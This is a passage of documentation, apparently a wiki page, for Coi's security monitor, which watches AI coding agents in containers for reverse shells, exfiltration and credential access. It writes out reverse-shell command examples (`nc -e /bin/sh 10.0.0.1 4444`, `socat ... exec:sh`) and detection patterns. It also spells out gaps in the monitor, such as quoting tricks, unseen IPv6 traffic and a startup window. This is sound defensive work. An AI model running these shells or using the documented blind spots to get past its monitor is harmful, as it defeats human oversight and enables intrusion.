# Security Monitoring

Coi includes a built-in security monitoring system that actively watches AI tool behavior and responds to potential threats in real-time. It is off by default: turn it on with `[monitoring] enabled = true` (see [Enabling Security Monitoring](#enabling-security-monitoring)). The built-in `hardened` [profile](Profiles#built-in-hardened-profile-safe-open-for-untrusted-repos) turns it on.

## Overview

When enabled, the security monitoring daemon provides:

- **Real-time threat detection** for reverse shells, data exfiltration, and credential scanning
- **Automated response** based on threat severity (log → alert → pause → kill)
- **Persistent audit logging** in JSON Lines format
- **nftables-based network monitoring** for kernel-level packet visibility (also needs `[monitoring.nft] enabled = true`)
- **Large file I/O detection** to catch data packaging/exfiltration attempts
- **Disk space monitoring** to prevent /tmp exhaustion

### When Monitoring Is Off

With monitoring off and the network mode `restricted`, `allowlist` or `none`, `coi shell` and `coi run` print this note to stderr when the session starts:

```text
Note: security monitoring is off; set [monitoring] enabled = true in your config to detect reverse shells, exfiltration and C2 traffic
```

In `open` and `learn` mode there is no note.

### Background and Detached Sessions

Monitoring (and the `max_duration` runtime limit) runs for as long as the container does — including `coi shell --background`, a detached tmux session, or leaving the agent with the container still running. A small supervisor process keeps it going after `coi shell` returns and stops when the container stops; `coi shell` prints a `[supervisor]` line saying what is covered and where it logs (`~/.coi/logs/<container>.stderr.log`).

If a monitor cannot start, coi prints a warning and the session goes on without that monitor. `Warning: Failed to start security monitor: <error>` means process and filesystem monitoring did not start; `Warning: Failed to start NFT monitoring: <error>` means nftables network monitoring did not start. The two monitors start separately, so one can run while the other does not. `coi run` prints the warning on stderr. In `coi shell` the supervisor starts the monitors, so the warning goes to `~/.coi/logs/<container>.stderr.log`, not the terminal. When the supervisor itself cannot start, `coi shell` starts the monitors and prints the warning itself.

### Containers in a Non-Default Incus Project

With `[incus] project` set to a project other than `default`, the monitor finds the container's processes and resource use in the `<project>_<name>` cgroup that Incus creates for it. A container with the same name in the `default` project is not watched in its place.

## Enabling Security Monitoring

Security monitoring has two subsystems. `[monitoring] enabled` is the master switch; nftables network monitoring additionally needs `[monitoring.nft] enabled`:

```toml
# ~/.coi/config.toml

# Process and filesystem monitoring (CPU-only, no kernel hooks required)
[monitoring]
enabled = true

# Network monitoring via nftables (requires nftables + systemd-journal access)
[monitoring.nft]
enabled = true
```

`[monitoring] enabled = true` activates process-level and filesystem-level threat detection — it watches spawned processes and file I/O rates. It requires no additional system privileges beyond what Coi already has, except the file watchers of [Sensitive File Access](#sensitive-file-access), which need coi to run as root or with `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` and `CAP_DAC_READ_SEARCH`.

`[monitoring.nft] enabled = true` activates kernel-level network monitoring via nftables, which logs packet metadata to systemd-journal. This subsystem requires `nftables`, `libsystemd`, and the current user to be in the `systemd-journal` group (see Setup below). Once it is set, `coi health` checks these prerequisites; it skips them while it is off (see [Health Checks](#health-checks)).

You can run process/filesystem monitoring without network monitoring, but network monitoring requires `[monitoring] enabled = true` as well — `[monitoring.nft] enabled = true` on its own starts nothing.

## Decoy Credential Files (`canary_files`)

With `canary_files = true` and `[monitoring] enabled = true`, `coi shell` and `coi run` write decoy credential files with random fake content into the home of the container's `code` user: files an attacker would target (`password.txt`, `.aws/credentials.bak`, `.ssh/id_rsa_prod`), so the home looks like it holds real credentials. Coi only plants them: reading one raises no threat yet. The built-in set can be replaced with `canary_paths` (paths relative to the home; `[]` plants none). An absolute path, `~`, `.` or `..` in an entry, or a path that lands in the workspace, is a config error (exit `5`).

- An existing file is never overwritten, and nothing is written on or below a mount or through a symlink. Planted and skipped paths are named in the session log (`coi run`: on stderr).
- A stopped container that starts again keeps its decoys. When a `coi shell` or `coi run` launch starts the container, a decoy deleted since it was planted is planted again with new content, if the list still names it. A launch into a container that is already running does not check the decoys planted before, so a deleted one is not replanted; it still plants listed decoys that were not planted yet, for example after `canary_files` is turned on.
- Nothing is planted, with a warning, when monitoring is off, or in a reused container that has the Incus guest API on (`security.guestapi` is not `false`).
- A repo's `.coi/config.toml` or project profile can turn `canary_files` on, but not off, and cannot set `canary_paths` (it is ignored with a warning).
- The built-in `hardened` profile sets `canary_files = true`. To turn it off there, use a profile of your own under `~/.coi/profiles` with `inherits = "hardened"` and `canary_files = false`.

## Threat Detection

The monitoring system detects multiple threat categories:

### Process-Level Threats

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Reverse shells (unambiguous) | Pattern matching on process commands (`nc -e`, interactive shells such as `bash -i`, a shell opening a `/dev/tcp/` connection to another machine, `socat EXEC:`, `socket.socket`, `fsockopen`, ...) | CRITICAL | Kill |
| Reverse shells (shell on a socket) | A shell whose stdin or stdout (fd 0 or 1) is a TCP socket, in any network namespace, also when its command line shows nothing suspicious. `reverse_shell_one_liners` does not lower it. Exception: if the image has no python3 and coi cannot read the shell's file descriptors from the host, only a socket of the shell's own network namespace counts. Running as root, coi reads the file descriptors from the host, so the image does not matter | CRITICAL | Kill |
| Reverse shells (interpreter one-liners) | `python -c` / `python3 -c` / `perl -e` / `ruby -e` / `php -r` **combined with a real network indicator** (a socket/tcp/udp keyword, an IP address, or a `host:port` endpoint). Severity is configurable — see [Interpreter one-liner policy](#interpreter-one-liner-policy-reverse_shell_one_liners) | CRITICAL (default) | Kill |
| Environment scanning | Command lines that read the environment (`env`, `printenv`, `/proc/*/environ`, language-specific env access patterns) or run grep/awk/sed with secret-related words (`token`, `key`, `password`, ...) | WARNING | Alert |
| Large file reads | Read amount or read rate exceeds a threshold (see [Filesystem Threats](#filesystem-threats)) | HIGH | Pause |
| Large file writes | Write amount or write rate exceeds the same thresholds as reads (see [Filesystem Threats](#filesystem-threats)) | HIGH | Pause |
| Suspicious process execution | Each new process, checked when it starts: its program name and command line against compiled-in patterns (such as `xmrig`, `gawk` with `/inet/tcp/`, `zsh` with `ztcp`, `node` with `child_process` and `net`), and against GTFOBins patterns and the Sigma rules of level high or critical once [`coi update patterns`](Updating-Coi) has downloaded them | HIGH; CRITICAL for a Sigma rule of level critical | Pause; Kill for CRITICAL |
| Process count spike | More than `process_count_threshold` processes in the container (off by default) | CRITICAL | Kill |
| Process spawn rate spike | The process count grows by more than `process_spawn_rate_threshold` from one poll to the next (off by default; the first poll only sets the baseline) | CRITICAL | Kill |
| Auth log events | Lines in the container's `/var/log/auth.log`, `/var/log/syslog` and `/var/log/audit/audit.log`. HIGH: a refused sudo command, sudo by a user not in sudoers, a failed `su`, an auditd authentication or command failure. WARNING: a failed SSH password, an SSH login with an unknown user, a PAM authentication failure, a root session opened, an auditd login or account failure | HIGH or WARNING | Pause for HIGH; Alert for WARNING |
| Suspicious ports | Open connections, checked each poll interval against the [same port list as nftables](#network-level-threats-nftables), except on a network inside the container (see the note on nested networks below) | HIGH; CRITICAL for 4444 and 5555; WARNING when the firewall rejects it, except 4444 and 5555 and an attempt to a host address the forward rules accept on that port (see the note on rejected attempts below) | Pause; Kill for 4444 and 5555; Alert for WARNING |
| Private or non-allowlisted addresses | Open connections, checked each poll interval, to a private address (RFC1918 or 100.64.0.0/10) in restricted, allowlist and none mode, or to an address outside the allowlist in allowlist and none mode, unless the container's forward rules allow that address on that port, the address is the container's own address, or the address is on a network inside the container (see the notes on nested networks and on addresses that leave the allowlist below) | WARNING when the firewall rejects it; HIGH for a burst of rejected attempts or a TCP connection past its handshake (see the note on rejected attempts below) | Alert; Pause for HIGH |

**Note:** The process-level monitor checks the TCP and UDP connections (IPv4 and IPv6) in the network namespace of every thread of every process in the container, also in a network namespace other than the container's, such as a nested Docker container or an `unshare -n` process. It finds these threads in the container's cgroup. When it cannot list the container's threads or read their network namespaces, it checks only the connections in the container's own network namespace; a thread whose network namespace it cannot read is skipped. When it cannot read the container's own connections, it checks only the host's connections from the container's IP address, so connections in other network namespaces are not checked; with no known container IP address, no connection is checked.

**Note:** The process-level monitor skips the Incus bridge gateway on port 53 (TCP and UDP) and UDP port 67 (DHCP). A resolver in the container keeps a socket to the DNS port, although the firewall drops DNS. The firewall accepts DHCP to the gateway. Any other port on the gateway is still flagged, except where the container's forward rules accept the gateway on that port (restricted mode, the LAN under `allow_local_network_access`, or a `[[network.hosts]]` entry naming the gateway on that port): there only a suspicious port you have not permitted explicitly is flagged.

**Note:** The process-level monitor does not flag a connection to a network inside the container, such as a nested Docker container on `docker0`, reached directly (e.g. `172.17.0.2:5432`) or through a published port. Such traffic never leaves the container. The monitor reads the container's IPv4 route table and skips a destination with a direct route (no gateway) to an interface other than `eth0`, `lo` or an interface with a default route. The skip applies to every process-level network check, also suspicious ports. Hosts on the subnet of `eth0` or of an interface with a default route, and private hosts reached through those interfaces, are still flagged. The container's own address is not flagged as a private address or as outside the allowlist - it never leaves the container; the suspicious-port check still applies to it. Nested IPv6 networks are not covered. When the monitor cannot read the route table, connections to a nested network are flagged as usual.

**Note:** In allowlist mode, an address that Coi resolved for an `allowed_domains` entry can leave the allowlist while a connection to it is still open. The process-level monitor does not report that connection as an address outside the allowlist if the previous poll saw the same connection (protocol and both endpoints) and did not flag it. So a long keep-alive or streaming connection does not pause the container. The private-address and suspicious-port checks still apply to it. A new connection to that address is flagged, and so is a connection that is missing from one poll and then comes back.

**Note:** The auth log events check reads at most the newest 1 MiB of a log each time it reads it, and only regular files. A symlinked log is read at its target when that target is an ordinary file on disk; a FIFO, a directory or a dangling symlink at the path is skipped. coi reads each log from the host when it can and from inside the container when it cannot. In a session that has a session log (`coi shell`; `coi run` has none), coi writes a message to that session log (`coi logs <container>`) once per log for a read cut short, a skipped log, or a log it gets no answer for on two reads in a row, and once each time it switches from reading a log on the host to reading it from inside the container. Apart from that switch message, coi reports nothing for a session that ends, a container that cannot answer (stopped, frozen or gone), or a log that is not there.

### Filesystem Threats

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Data exfiltration (read) | Reading more than `file_read_threshold_mb` (default 50 MB) in one poll interval, or faster than `file_read_rate_mb_per_sec` (default 10 MB/s) | HIGH | Pause |
| Data exfiltration (write) | Writing (tar, dd, etc.) past the same two thresholds; there is no separate write setting | HIGH | Pause |
| /tmp exhaustion | The filesystem that holds `/tmp` is more than 80% full | WARNING | Alert |

**Note:** The read and write amounts come from the container's cgroup `io.stat`. Where the workspace is on its own disk, only I/O on that disk counts, so installing packages or pulling images does not count as a large workspace read; the alert is titled "Large workspace read detected" (or write). Where coi cannot tell the two apart, all block I/O of the container counts and the alert is titled "Large container I/O read detected" (or write). This is so when the workspace and the container's root filesystem share a disk, when either has no block device of its own (for example a zfs or btrfs storage pool), or when coi cannot read the devices. A workspace shared over virtiofs (the default macOS setup) has no block device in the VM that runs coi, so all block I/O of the container counts, and I/O on the workspace files themselves is not in the count. When all block I/O of the container counts, I/O through a stack of loop, dm or md devices counts once, not once per layer. The total can be too low: separate I/O on two layers of one stack, such as a loop device and the disk below it, can count as one. It can also be too high. Where sysfs does not say which devices are under a device, coi counts that device's I/O on top of the total of the rest of its stack, so the same I/O can count more than once. Some writes count more than once, for example writes to a RAID1 mirror (once per disk), writes to an md RAID10 array (once per mirror copy), writes to an LVM raid0, raid10 or mirror volume with three or more images, and writes through dm-crypt with `no_write_workqueue`.

**Note:** `file_read_rate_mb_per_sec = 0` does not turn the read and write rate check off: coi treats 0 as unset and keeps the value from a lower-priority config file, or the default of 10 MB/s if none sets one. A negative value in `~/.coi/config.toml` turns the rate check off; from a project's `.coi/config.toml` it is ignored with a warning, because it would switch the check off. A profile's `config.toml` rejects a negative value (the schema accepts only 0 or more).

**Note:** The read and write thresholds are not checked while a session's monitor starts up. The first sample only stores the I/O counters — the baseline. From that sample until the first poll interval under every threshold, at most 30 seconds, the large read and write threats are not raised: a tool reading its own files at start-up is not exfiltration. I/O still over the thresholds when those 30 seconds are up is reported then; I/O that ends before that is not reported. A session opens the window when a tool starts right after the monitor: `coi shell`, `coi run --prompt`, and the supervisor that keeps monitoring after `coi shell` returns. A `coi run` command without `--prompt` is checked from its first poll interval. [`coi monitor`](Audit-Log) opens the window at its first sample whatever the container is running; a one-shot `coi monitor` takes only that first sample, so it measures no read or write. Detection after the window closes checks the read and write thresholds on every poll interval, as the table above describes. The other checks (network, processes, /tmp) run from the first poll interval. No setting changes the window.

### Sensitive File Access

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Credential file reads | A process opens `/etc/shadow`, `/etc/gshadow` or one of root's SSH private keys (`/root/.ssh/id_rsa`, `id_ecdsa`, `id_ed25519`, `id_dsa`) | HIGH | Pause |
| Critical system file writes | A process writes to `/etc/shadow`, `/etc/sudoers` or `/root/.ssh/authorized_keys` | CRITICAL | Kill |
| System persistence writes | A process writes to `/etc/passwd`, `/etc/gshadow`, `/etc/crontab` or root's `.bashrc`, `.profile` or `.bash_profile` | HIGH | Pause |
| User persistence and credential file writes | A process creates, writes or replaces (renames over) the `~/.ssh/authorized_keys`, `~/.bashrc`, `~/.profile` or user crontab of the container's `code` user (`code` by default, set by `[incus] code_user`), or a tool credential file in the `code` user's home or in `/root` (see the note below) | HIGH | Pause |

**Note:** Reads of `/etc/shadow` by `sudo`, `su` and PAM's `unix_chkpwd` are not flagged, so `sudo` in the container does not pause it; `sudoedit` (`sudo -e`) reads are flagged.

**Note:** A file access from the host normally raises no threat here: `coi file pull` or `incus file pull` of a watched file such as `/etc/shadow`, or a push onto a watched path, comes from outside the container, and the watcher drops the event when it can see that the opening process is a host process. It cannot always tell: when the host process has already exited by the time the event is checked, the event is kept and can raise a threat. Accesses inside the container are flagged, except the reads listed in the note above and in the next note.

**Note:** The watched tool credential files are those of every tool in coi's credential catalog, whichever tool runs: `~/.claude/.credentials.json`, `~/.pi/agent/auth.json`, `~/.codex/auth.json`, `~/.ollama/id_ed25519` and goose's credential files under `~/.config/goose`, such as `secrets.yaml`. omp's `~/.omp/agent/agent.db` is not watched. The same files are watched in `/root` (e.g. `/root/.claude/.credentials.json`): on an image without the `code` user, the session runs as root and coi copies the credential files of the tool it runs there at session start (a plain `coi shell` that reuses a container copies them only while the container has none of the tool's config files yet). coi copying the credential files into the container at session start and `coi file push` are not flagged, and reads of these files are not flagged. A tool that refreshes its token in its credential file, a `sudo <tool> login` in a `code` user session, or an installer that adds a line to `~/.bashrc` also pauses the session (if `auto_pause_on_high` is enabled).

**Note:** For the system files, the watcher resolves each watched path inside the container's root: a symlinked path (for example `/root/.ssh` pointing at another directory) is watched at the target the container sees, and a file on a different filesystem than the container root (for example a separate volume) is not watched, while a bind mount of the container's own files stays watched. This resolution needs `openat2` (Linux 5.6); without it no system file is watched. The `code` user's files and the tool credential files use a separate watcher and are not affected by this.

**Note:** These checks need coi to run as root or with `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE` and `CAP_DAC_READ_SEARCH`. For the system files: without `CAP_SYS_ADMIN` the session log says sensitive file monitoring is disabled; with it but without the other two, or on a kernel before 5.6, the log says no sensitive file could be marked. For the `code` user's files and the tool credential files in `/root`: without `CAP_SYS_ADMIN` (or on a kernel before 5.9) the session log says user persistence and credential file monitoring is disabled; without `CAP_SYS_PTRACE` and `CAP_DAC_READ_SEARCH` the files are not watched and nothing is logged.

### Network-Level Threats (nftables)

| Threat | Detection Method | Severity | Response |
|--------|-----------------|----------|----------|
| Private network access | Connections to private addresses (RFC1918: 10.x, 172.16.x, 192.168.x; and 100.64.0.0/10), except in `open` and `learn` mode | WARNING when the firewall rejects it; HIGH for a burst or a TCP connection past its handshake | Alert; Pause for HIGH |
| Address outside the allowlist | In allowlist and none modes, connections to an address outside the allowlist that the firewall does not allow on that port (in `none` mode the allowlist is empty, so every address counts as outside it) | WARNING when the firewall rejects it; HIGH for a burst or a TCP connection past its handshake | Alert; Pause for HIGH |
| Metadata endpoint | Access to 169.254.169.254 (cloud metadata service) | CRITICAL | Kill |
| Suspicious ports | Connections to common C2/backdoor ports (1234, 4444, 5555, 6666, 6667, 6697, 8080, 12345, 31337) | CRITICAL, except, in restricted, allowlist and none mode, a private address that the firewall does not allow on that port (see the note on check order below) | Kill |
| DNS anomalies | More than `dns_query_threshold` logged packets for port 53 per minute, or, in restricted mode, a query to a resolver that the firewall does not permit on port 53 (in `open` and `learn` mode, any resolver). See the note on DNS checks below | WARNING | Alert |

**Note:** The process-level monitor checks the same ports with a different severity (see [Process-Level Threats](#process-level-threats)).

**Note:** In `open` and `learn` mode, which allow LAN traffic, a connection to a private address raises no private network access threat, so it does not pause the container even with `auto_pause_on_high` on. The suspicious-port check still applies: a connection to one of the C2/backdoor ports above on a LAN host is flagged. To keep LAN connections detected, use `restricted` or `allowlist` mode.

**Note:** In restricted, allowlist and none mode, the private network check runs before the suspicious-port check. A connection to a private address on one of the C2/backdoor ports above is rated as private network access (WARNING when the firewall rejects it, HIGH for a burst or a TCP connection past its handshake), not CRITICAL. A private address the firewall allows on that port skips the private network check, so the suspicious-port check applies to it (see the next note).

**Note:** In restricted and allowlist mode, a private address the firewall deliberately allows on that port - a [`[[network.hosts]]`](Static-Host-Entries#security-monitoring) entry on its `ports` (also one added at runtime with `coi hosts add`), a LAN resolver pinned with `dns_servers`, or the LAN under `allow_local_network_access` - is not reported as private network access. The check reads the container's live firewall rules, so another port on the same host is still flagged - except a host address the forward rules accept on that port anyway, such as the bridge gateway in restricted mode (see the note on rejected attempts below). The suspicious-port check is exempted only for a host and port you permitted explicitly: a `[[network.hosts]]` entry with that port in `ports` (or `coi hosts add ... --ports`), or, in allowlist mode, an `allowed_domains` entry with that port as a `:ports` suffix, such as `"203.0.113.5:8080"`. The exemption holds in both monitors. A host permitted without `ports`, another port on that host, and any other host on one of the C2/backdoor ports above are still flagged.

**Note:** The nftables monitor sees only IPv4 traffic that the host forwards. It does not see connections from the container to the Incus bridge gateway or to any other address of the host. Forwarded IPv6 traffic is not seen either: every LOG rule matches IPv4 only.

**Note:** The DNS checks see only IPv4 DNS traffic that the host forwards, not queries to the gateway. The volume check counts logged packets for port 53, not queries: it counts each logged packet once, even when several nftables rules log it. A port-53 packet is always logged when its destination is a private address or the metadata endpoint, or when it is UDP and `log_dns_queries = true` (the default); any other port-53 packet is logged only by the rate-limited rule (`rate_limit_per_second`), so it counts only while that rule logs it. A packet that an earlier check reports, such as private network access or an address outside the allowlist, is not counted and gets no resolver check. In allowlist mode, the firewall rejects every forwarded DNS query, but the resolver check reports none: an earlier check reports a resolver outside the allowlist, a query to a public allowlisted resolver is not reported, and a query to a private allowlisted resolver is reported as private network access. When coi cannot get the gateway IP, the resolver check does not run.

**Note:** In restricted, allowlist and none mode, a connection attempt that the firewall rejects is a WARNING: it is audited and alerted, and does not pause the container. The threat description in the alert and the audit log says it was rejected by the firewall. This applies to every HIGH network check of the process-level monitor (private address, address outside the allowlist, suspicious port) and to the private network and allowlist checks of the nftables monitor. The CRITICAL checks are not affected: the metadata endpoint, ports 4444 and 5555 in the process-level monitor, and every suspicious port in the nftables monitor, except on a private address, which the private network check rates first. An attempt is a non-TCP packet or socket, or a TCP connection that has not passed its handshake (process-level monitor: state `SYN_SENT`; nftables monitor: a SYN without ACK). Rejected attempts to `rejected_burst_threshold` (default 10) distinct destinations (address and port) within `rejected_burst_window_sec` (default 60) seconds are HIGH, so a scan still pauses the container under `auto_pause_on_high`. A flagged TCP connection past its handshake got through, so it stays HIGH. [`coi monitor`](Audit-Log) runs the network checks of the process-level monitor and rates rejected attempts as it does, with the same exemptions for a private address the firewall deliberately allows on that port and for a host and port you permitted explicitly (see the notes above). It checks with the `[network]` and `[monitoring]` settings of the `coi shell` session that started the container's [supervisor](#background-and-detached-sessions) after the container last started; a later `coi shell` that attaches to the running container does not change them. Without such a session, for example for a `coi run` container, a `coi shell` session with `[monitoring] enabled` off and no `[limits.runtime] max_duration`, or a container started again with `coi container start`, it uses the config that coi loads in the current directory (see [Configuration Hierarchy](Configuration#configuration-hierarchy)). When coi cannot get the container's IP address, it cannot check the firewall rules, and rejected attempts stay HIGH. The verdict reads only the container's forward rules. Attempts to the host itself go through the host's input chain (see [Network Isolation](Network-Isolation#container-access-to-host-services)), which coi does not read: an attempt to a host address the forward rules accept on that port - the bridge gateway on every port in restricted mode, a LAN address under `allow_local_network_access` - counts as not rejected, so on a suspicious port it stays HIGH even when the input chain rejects it, and on any other port no check fires: it raises no threat and does not count for the burst.

## Threat Levels

| Level | Description | Default Action |
|-------|-------------|----------------|
| INFO | Normal activity, logged for audit | Log only |
| WARNING | Suspicious but not necessarily malicious | Alert user |
| HIGH | Likely malicious, requires attention | Pause container (if `auto_pause_on_high` enabled) |
| CRITICAL | Confirmed malicious activity | Kill container if `auto_kill_on_critical` is enabled (pause a container the check sees as persistent; see [Automated Response](#automated-response)) |

## Automated Response

The system responds based on threat severity:

1. **Log**: Record the event for later review
2. **Alert**: Display warning to user in real-time
3. **Pause**: Suspend the container (user can resume it with `coi unfreeze` or kill it)
4. **Kill**: Delete the container immediately (`incus delete --force`): everything installed or changed inside it is lost. The workspace, other host directories mounted into the container and a [`forensics_on_kill`](#preserving-a-killed-container-for-forensics-forensics_on_kill) copy survive. A persistent container (`[container] persistent = true`, or marked with [`coi persist`](Container-Lifecycle-and-Sessions#coi-persist)) is paused instead and kept: the security notice names the threat and says the container was not deleted because it is persistent, and `coi list` shows `Reason: monitor:<threat title>`. When the check before the kill does not see the container as persistent, it goes to the kill. A delete-protected container that reaches the kill is stopped and kept, unless it is ephemeral (Incus deletes an ephemeral container on stop regardless): it gets the notice `Container <name> STOPPED, not deleted because it is delete-protected, due to critical security threat. To delete it: coi container unprotect <name>` instead of the KILLED notice (see [Container Operations - Start/Stop/Delete](Container-Operations#startstopdelete))

### Unfreezing Paused Containers

When a container is paused due to a HIGH threat, or a persistent container due to a CRITICAL threat, you can investigate and unfreeze:

```bash
# List frozen containers
coi list

# Unfreeze a specific container
coi unfreeze <container-name>

# Unfreeze all frozen Coi containers
coi unfreeze
```

An auto-pause records the reason `monitor:<threat title>` on the container. `coi list` shows it on a `Reason:` line, and `coi list --json` in `state_reason` (see [Container Operations - Stop and Freeze Reason](Container-Operations#stop-and-freeze-reason)). `coi unfreeze` clears it.

`coi unfreeze` also takes an [alias](Container-Lifecycle-and-Sessions#aliases-and-slots): `coi unfreeze <alias>` unfreezes the frozen container of that alias, and `<alias>-<N>` names its slot `N`.

`coi unfreeze` resumes a container only under its network policy. A frozen container may hold no firewall rules (a session whose save failed keeps the container and removes its rules), and starting it then would run it unfiltered. What happens depends on the policy the container's session saved:

- **Its policy is still in place:** it is left exactly as it is (its mode, its `coi hosts add` entries, its learned addresses) and the container resumes.
- **Its policy was torn down, and nft can enforce it:** coi rebuilds it around the resume - blocks egress while the container is frozen, resumes it, and applies the saved policy. A `coi shell` / `coi run` session records that policy; `coi container start` / `launch` record it for a container whose name starts with the container prefix. A failed policy write only warns and the container keeps running. If the rebuild before the resume fails, the container stays frozen and coi reports the error. If the setup after the resume fails, coi freezes the container again and reports the error; if that second freeze fails too, the container keeps running and the error says so.
- **Its policy needs rules nft cannot enforce** (nft not installed, no passwordless sudo, `use_sudo = false` in the saved policy): the container stays frozen and coi exits with an error. The exception: in `open` or `learn` mode with `block_metadata_endpoint = false` there is nothing to enforce without nft, and the container resumes.
- **It has no saved policy** (started with plain `incus` commands, or its session's policy write failed): coi cannot rebuild what it never recorded, so the container resumes only when a complete coi policy is already in place; otherwise it stays frozen whatever the mode.

Each case that keeps the container frozen ends with an error naming the cause; the fixes are under [Troubleshooting - Container Paused by Security Monitoring](Troubleshooting#container-paused-by-security-monitoring). In the unfreeze-all form (`coi unfreeze` with no name), a failed container stays frozen and is reported, the others are still tried, and the command still exits with an error - only a failed setup after the resume whose second freeze also failed leaves the failed container running.

With `auto_pause_on_high` enabled:

- A HIGH threat on a frozen container, whoever froze it (an earlier auto-pause, [`coi freeze`](Container-Operations#freeze-containers) or `incus pause`), is only logged, with the action `logged (already paused)` (see [Audit Log](Audit-Log)).
- A HIGH threat on a running container, also after `coi unfreeze`, pauses it, except a repeat that the monitor deduplicates (see [Threat Deduplication](#threat-deduplication)).

**Note:** Only containers in the Frozen state can be unfrozen. Review the audit log before unfreezing to understand what triggered the pause.

### Preserving a Killed Container for Forensics (`forensics_on_kill`)

An auto-kill fires exactly when the container's state is most worth
investigating — but by default the killed container is deleted, so only the
audit log, the workspace and other host directories mounted into it survive. A
persistent container is paused instead of killed, so no copy is made. A copy of
one is only made when the check before the kill does not see the container as
persistent — because the persistence key cannot be read or is not set to
`true`, or the container was marked persistent after the check. A
delete-protected container that reaches the kill is stopped and kept unless it
is ephemeral (see [Automated Response](#automated-response)). Set
`forensics_on_kill = true` to keep the evidence:

```toml
[monitoring]
auto_kill_on_critical = true
forensics_on_kill = true    # opt-in; default false
```

When enabled, the responder copies the still-running container to a stopped,
non-ephemeral `<container>-forensics-<timestamp>` before the kill, so the
on-disk state at the moment of the threat survives the response ("snapshot
state for investigation before deactivating", per Trail of Bits'
[VMs won't contain cyber-capable agents](https://blog.trailofbits.com/2026/08/26/vms-wont-contain-cyber-capable-agents/)).
Inspect or revive it with ordinary Incus commands, and dispose when done:

```bash
incus list <container>-forensics-*        # find the preserved copy
incus file pull <name>/path/to/file ./    # pull artifacts out
incus start <name> && incus exec <name> -- sh   # or boot it read/inspect
incus delete --force <name>               # dispose when finished
```

At most 3 copies are kept per container (oldest pruned) so repeated incidents
cannot fill the pool; on a btrfs/zfs pool each copy is a near-instant COW
reflink. Each copy is made with both protection keys
(`security.protection.delete` and `user.coi.delete_protection`) and the
persistence key (`user.coi.persistent`) set to `false`, so the pruning can
delete a copy of a delete-protected container. A copy is not persistent, even
when its original is, so `coi clean` deletes it like any other stopped
container, without `--include-persistent` (`[clean] stopped_older_than` still
applies). `forensics_on_kill` is off by default because preserving a container
on every kill would otherwise accumulate stopped containers — enable it
deliberately when you want post-incident forensics.

### Interpreter one-liner policy (`reverse_shell_one_liners`)

Reverse-shell detection splits interpreter patterns into two classes:

- **Unambiguous** — `nc -e`, `socat`, `EXEC:`, `SYSTEM:`, `/dev/tcp/`,
  `/dev/udp/`, an interactive shell (`bash -i` / `sh -i`), and socket keywords
  like `socket.socket` / `fsockopen`. These fire at CRITICAL regardless of the
  setting below — a plain loopback `socat` or a `/dev/tcp/` probe of this machine
  raises no reverse-shell alert (see the `socat` and `/dev/tcp/` notes below) —
  and with monitoring on, only `auto_kill_on_critical = false` prevents the kill,
  or the pause of a persistent container.
- **Interpreter one-liners** — `python -c`, `python3 -c`, `perl -e`, `ruby -e`,
  `php -r`. A coding agent runs these constantly for legitimate work, so they are
  flagged **only when the command also carries a real network indicator** (a
  `socket`/`tcp`/`udp` keyword, an IP address, or a `host:port` endpoint — local
  addresses such as `127.0.0.1` or `localhost` don't count). A colon alone is
  not an indicator, although an agent's one-liners nearly always contain a colon
  (a `PATH`, a dict literal like `{"k": v}`, a URL, a timestamp).

Both classes match only the commands a process runs and the code it passes to
an interpreter, not text in another program's arguments. In each process's
command line the monitor matches:

- the program and its first argument, by the program's base name and also by
  the kernel's name for the process. A program path that carries a space is one
  program word, so `/tmp/my dir/nc -e /bin/sh 10.0.0.1 4444` and
  `/tmp/my socat tcp:10.0.0.1:4444 exec:sh` match like the same program under a
  path without a space;
- the whole command of an interpreter given inline code (such as `python -c`,
  `perl -e`, `ruby -e`, `php -r` / `-B` / `-R` / `-E`, also with a versioned
  name such as `python3.12` or `php8.3`), and of `powershell`, `pwsh` and
  `socat`;
- the applet command of `busybox <applet> ...`;
- the whole command of any program whose first two non-option arguments are a
  socat network address (such as `tcp:host:port`) and an `EXEC:` or `SYSTEM:`
  address, in either order: a copied or renamed `socat`. The monitor strips a
  matched pair of quotes from the address keyword, the host or the port, and
  drops a backslash and keeps the character after it, so all of these match:
  `tcp:127."0.0".1:4444`, `"tcp":host:port`, `'exec':sh`, `t\cp:host:port` and
  `e\xec:sh`. It drops the backslash even in a spelling socat itself refuses,
  such as `\tcp:`, so that alerts too. The keyword left after the stripping must
  still be a socat address keyword:
  `"tcpSocket":host:port` and `t\cpSocket:host:port` are not socat addresses. A
  mismatched quote pair is not stripped, so it hides the address when it
  encloses the keyword, the host, the whole port, or the whole `EXEC:` or
  `SYSTEM:` word (`"tcp':host:4444`, `tcp:"host':4444`, `tcp:host:"4444'`,
  `"exec':sh`, `"system':sh`); around the whole network address it does not,
  and `"tcp:host:4444'` matches. The same stripping applies to the whole
  command of `socat` itself and to the socat-address test below;
- each command of a shell's `-c` payload, also behind `eval` and wrappers such
  as `env`, `nohup` or `exec`, matched the same way. A payload nested more than
  4 levels deep is matched as a whole. Comments (from a `#` that starts a word
  to the end of the line) and here-document bodies (the lines after a `<<WORD`
  or `<<-WORD` operator, also with a quoted delimiter such as `<<'EOF'`, up to
  the delimiter line) are text, not commands. The command that has the
  here-document, such as `cat > notes.md <<EOF`, and the commands before and
  after it are still matched. A `<<` inside `[ ]`, `${ }`, `$[ ]` or `(( ))`,
  or after an unquoted `[` that is not closed, is not a here-document operator,
  so the lines after it are matched as commands. When a shell runs a body as
  code (`bash <<EOF`, `cat <<EOF | sh`), each program it starts is a process
  of its own, matched on its own command line.

Where a whole command is matched, a pattern counts only at the start of a word,
not glued to an ASCII letter, digit, `_`, `.` or `-` before it. A path before
it still counts as a word start: `/usr/bin/nc -e` and `/bin/sh -i` match.

`/dev/tcp/` and `/dev/udp/` are an exception to the command scope above: a
shell opens them in a redirection, which can follow any word, so they are
matched in the whole command line of a shell process, also in the arguments of a command in its `-c`
payload. They match when the command line has an occurrence at the start of a
word and an occurrence with an endpoint that is not a probe of this machine;
these can be two different occurrences. A probe of this machine is a literal
`localhost`, loopback or unspecified address (such as `127.0.0.1` or `0.0.0.0`)
followed by a port, as in `/dev/tcp/localhost/5432`. A bare `/dev/tcp/` never
matches. In other programs they never match.

A match of `socat` or `powershell` counts only when the process's whole command
line, not only the matched part, also has a network indicator. A match of
